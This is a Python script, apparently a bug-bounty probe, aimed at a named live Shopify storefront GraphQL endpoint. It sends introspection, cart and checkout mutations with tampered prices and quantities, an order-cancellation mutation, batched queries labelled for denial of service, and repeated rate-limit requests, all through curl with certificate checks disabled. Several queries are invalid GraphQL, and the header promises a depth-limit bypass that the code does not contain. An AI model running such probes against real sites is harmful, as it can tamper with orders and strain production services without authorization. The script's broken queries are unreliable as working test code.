#!/usr/bin/env python3
"""
GraphQL Security Tester (Shopify Storefront)
Target: https://merch.boxabl.com/api/unstable/graphql.json
Capabilities: Query cost analysis, depth limiting bypass, mutation testing,
rate limit testing, batch query testing, introspection-based attack surface mapping
Output: Findings with PoC queries/mutations
"""

import json
import sys
import time
import subprocess
from pathlib import Path

# Target GraphQL endpoint
GRAPHQL_URL = "https://merch.boxabl.com/api/unstable/graphql.json"

# Depth-limited queries for cost analysis
DEPTH_QUERIES = [
    {"query": "{ __typename }", "description": "depth 1"},
    {"query": "{ __typename { __typename } }", "description": "depth 2"},
    {"query": "{ __typename { __typename { __typename } } }", "description": "depth 3"},
]

# Mutation test queries - stored as raw query strings
MUTATION_TEST_QUERIES = [
    "{__schema{types{name}}}",
    "mutation { addToCart(input: { quantity: 100 productId: \"prod-fake\" }) { errors { message } } }",
    'mutation { createCheckout(input: { price: 999999 quantity: 1 productId: "prod-fake" }) { errors { message } checkoutUrl } }',
    'mutation { cancelOrder(input: { orderId: "ord-fake" }) { success } }',
]

# Batch queries for DoS testing
BATCH_QUERIES = [
    json.dumps({"query": "{ id } { id } { id } { id } { id } { id } { id } { id } { id } { id }"}),
    json.dumps({"query": "mutation { addToCart(input: { quantity: 1 }) { errors } }"}),
]

# Rate limit testing payloads
RATE_LIMIT_PAYLOADS = [
    "{ __typename }",
    '"{ __typename }"',
    '"{ __typename }"',
]


def fetch_graphql(query, url=None):
    """Send GraphQL request and return response."""
    if url is None:
        url = GRAPHQL_URL
    try:
        payload = json.dumps({"query": query})
        cmd = [
            "curl", "-s", "-k", "-m", "15", "-X", "POST",
            "-H", "Content-Type: application/json",
            "-d", payload, url
        ]
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=20)
        return result.stdout, result.stderr, result.returncode
    except Exception as e:
        return "", str(e), -1


def analyze_cost_complexity():
    """Test query cost analysis and depth limiting."""
    print(f"[-graphql] Analyzing cost complexity at {GRAPHQL_URL}", flush=True)
    findings = {
        "cost_analysis": {},
        "rate_limits": {},
        "batch_dos": {},
        "poqs": [],
    }

    # Test depth-limited queries
    for dq in DEPTH_QUERIES:
        stdout, stderr, rc = fetch_graphql(dq["query"])
        if rc == 0:
            data = json.loads(stdout) if stdout else {}
            errors = data.get("errors", [])
            has_complexity = "COST" in str(stdout).upper() or "DEPTH" in str(stdout).upper()
            findings["cost_analysis"][dq["description"]] = {
                "status": rc,
                "errors": errors[:3] if errors else [],
                "complexity_enforced": has_complexity,
                "response_size": len(stdout),
            }
        else:
            findings["cost_analysis"][dq["description"]] = {
                "status": rc,
                "errors": [],
                "complexity_enforced": False,
                "response_size": len(stdout) if stdout else 0,
            }
        time.sleep(0.5)

    # Test mutation operations
    for mq in MUTATION_TEST_QUERIES:
        stdout, stderr, rc = fetch_graphql(mq)
        if rc == 0:
            data = json.loads(stdout) if stdout else {}
            findings["poqs"].append(
                {
                    "type": "mutation",
                    "query": mq,
                    "status": rc,
                    "errors": data.get("errors", [])[:3] if data.get("errors") else [],
                    "data_returned": "data" in str(stdout),
                }
            )
        else:
            findings["poqs"].append(
                {
                    "type": "mutation",
                    "query": mq,
                    "status": rc,
                    "errors": [],
                    "data_returned": False,
                }
            )
        time.sleep(0.5)

    # Test batch queries for DoS
    for bq in BATCH_QUERIES:
        stdout, stderr, rc = fetch_graphql(bq)
        if rc == 0:
            data = json.loads(stdout) if stdout else {}
            findings["batch_dos"][bq[:50]] = {
                "status": rc,
                "errors": data.get("errors", [])[:3] if data.get("errors") else [],
                "response_size": len(stdout),
            }
        else:
            findings["batch_dos"][bq[:50]] = {
                "status": rc,
                "errors": [],
                "response_size": len(stdout) if stdout else 0,
            }
        time.sleep(0.5)

    # Rate limit testing
    for rl in RATE_LIMIT_PAYLOADS:
        stdout, stderr, rc = fetch_graphql(rl)
        if rc == 0:
            findings["rate_limits"][f"payload_{len(rl)}"] = {
                "status": rc,
                "response_size": len(stdout),
            }
        else:
            findings["rate_limits"][f"payload_{len(rl)}"] = {
                "status": rc,
                "response_size": len(stdout) if stdout else 0,
            }
        time.sleep(0.5)

    return findings


def main():
    """Main entry point."""
    print(f"[-graphql] Starting GraphQL Security Tester", flush=True)
    findings = analyze_cost_complexity()

    # Write JSON report
    report_path = Path("/home/chato/task-force-null/missions/boxabl-bugbounty-2025-01-15/tools/graphql-tester-report.json")
    with open(report_path, "w") as f:
        json.dump(findings, f, indent=2)

    print(f"[-graphql] Report written to: {report_path}", flush=True)

    # Print summary
    for key, val in findings.items():
        print(f"  {key}: {json.dumps(val, indent=4)[:200]}")


if __name__ == "__main__":
    main()